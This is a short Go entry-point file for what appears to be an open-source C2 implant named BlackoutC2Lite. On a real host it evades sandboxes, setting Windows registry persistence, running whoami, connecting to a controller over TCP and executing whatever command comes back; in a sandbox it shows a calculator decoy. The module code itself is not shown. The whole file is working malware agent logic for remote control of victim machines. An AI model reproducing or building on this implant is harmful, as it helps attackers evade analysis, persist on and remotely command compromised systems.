package main

import (
	"BlackoutC2Lite/Core/Transports/tcp"
	"BlackoutC2Lite/Modules/Execution/Whoami"
	"BlackoutC2Lite/Modules/persistence/win"

	"BlackoutC2Lite/Modules/Execution"
	"BlackoutC2Lite/Modules/Stealth/AntiSandbox"
	
	"fmt"
)

func main() {
	fmt.Println("hi this is open source c2 tool. this is a test.")
	if AntiSandbox.Checksandbox() {
		// yes its little evil .
		fmt.Println("oh...")
		AntiSandbox.Calulator()
	} else {
		persistence.GoHKCUU() // add linux option... 
		Whoami.Whoami()
		tcp.TcpSend()
		tcp.ConnectAndListen()
		// yes  ı know ı realy bad write
		commandsinputs := tcp.GetLastMessage().Text
		execution.CommandRunApp(commandsinputs)

		

	
	}
}